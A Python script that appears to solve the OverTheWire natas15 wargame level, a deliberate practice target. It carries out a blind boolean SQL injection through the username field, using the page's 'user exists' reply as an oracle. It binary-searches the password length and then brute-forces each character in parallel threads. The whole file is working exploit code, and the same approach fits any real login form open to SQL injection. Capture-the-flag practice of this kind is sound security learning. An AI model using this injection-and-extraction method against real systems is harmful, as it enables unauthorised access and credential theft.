import requests
import string
from concurrent.futures import ThreadPoolExecutor, as_completed

URL = "http://natas15.natas.labs.overthewire.org" #?debug=true
AUTH = ("natas15", "<password>")
CHARACTERS = string.ascii_lowercase + string.ascii_uppercase + string.digits

def oracle(condition):
    r = requests.post(URL, auth=AUTH, data={"username": f'natas16" AND {condition} #'})
    return "This user exists." in r.text

def find_length_of_password():
    lo, hi = 1, 128
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(f"LENGTH(password) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
    return lo
PASSWORD_LENGTH = find_length_of_password()

slots = ["."] * PASSWORD_LENGTH

def render():
    print("".join(slots), end="\r", flush=True)

def find_char_at_index(index):
    for c in CHARACTERS:  
        if oracle(f'BINARY SUBSTRING(password, {index}, 1) = "{c}"'):
            return index, c
    return index, "?"

def brute_force():
    with ThreadPoolExecutor(max_workers=16) as exc:
        futures = {exc.submit(find_char_at_index, i): i for i in range(1, PASSWORD_LENGTH + 1)}
        render()
        for future in as_completed(futures):
            index, char = future.result()
            slots[index - 1] = char
            render()
    print()

brute_force()